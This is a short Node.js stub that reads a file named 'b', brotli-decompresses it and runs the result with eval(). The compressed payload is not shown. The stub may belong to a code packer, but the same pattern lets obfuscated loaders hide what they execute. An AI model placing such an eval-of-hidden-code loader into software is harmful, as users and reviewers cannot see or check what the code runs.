let F=require('fs'),Z=require('zlib'),
B=F.readFileSync(
__dirname+'/b'),
d=''+Z.brotliDecompressSync(B)
eval(d)
